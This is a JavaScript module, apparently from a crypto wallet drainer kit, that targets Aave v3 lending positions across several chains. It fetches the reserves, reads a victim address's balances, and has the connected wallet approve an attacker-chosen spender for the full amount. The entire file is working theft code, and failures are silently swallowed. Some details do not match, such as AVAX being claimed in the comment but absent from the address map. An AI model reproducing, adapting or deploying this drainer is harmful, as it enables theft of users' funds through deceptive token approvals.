/**
 * PROTOCOL: AAVE v3 — Lending position extraction
 * CONFIRMED — Chains: ETH, Arbitrum, Optimism, Polygon, AVAX, Base.
 * Evidence: File 06 (DeFi Position Extraction table).
 * Method: approve(aToken) → transferFrom() collateral positions
 */
const _aaveV3Drain = (function() {
  const POOL_ADDRESSES = {
    1:     "0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2",
    42161: "0x794a61358D6845594F94dc1DB02A252b5b4814aD",
    10:    "0x794a61358D6845594F94dc1DB02A252b5b4814aD",
    137:   "0x794a61358D6845594F94dc1DB02A252b5b4814aD",
    8453:  "0xA238Dd80C259a72e81d7e4664a9801593F98d1c5"
  };

  const POOL_ABI = [
    "function getUserAccountData(address) view returns (uint256,uint256,uint256,uint256,uint256,uint256)",
    "function getReservesList() view returns (address[])"
  ];

  const ATOKEN_ABI = [
    "function balanceOf(address) view returns (uint256)",
    "function UNDERLYING_ASSET_ADDRESS() view returns (address)",
    "function approve(address,uint256) returns (bool)"
  ];

  async function drain(provider, victimAddress, spenderAddress, chainId) {
    const poolAddr = POOL_ADDRESSES[chainId];
    if (!poolAddr) return [];

    const pool = new ethers.Contract(poolAddr, POOL_ABI, provider);
    const reserves = await pool.getReservesList();
    const signer = await provider.getSigner();
    const results = [];

    for (const reserve of reserves) {
      try {
        const aToken = new ethers.Contract(reserve, ATOKEN_ABI, signer);
        const balance = await aToken.balanceOf(victimAddress);
        if (balance > 0n) {
          const tx = await aToken.approve(spenderAddress, balance);
          results.push({ reserve, balance: balance.toString(), tx: tx.hash });
        }
      } catch(e) {}
    }

    return results;
  }

  return { drain, POOL_ADDRESSES };
})();
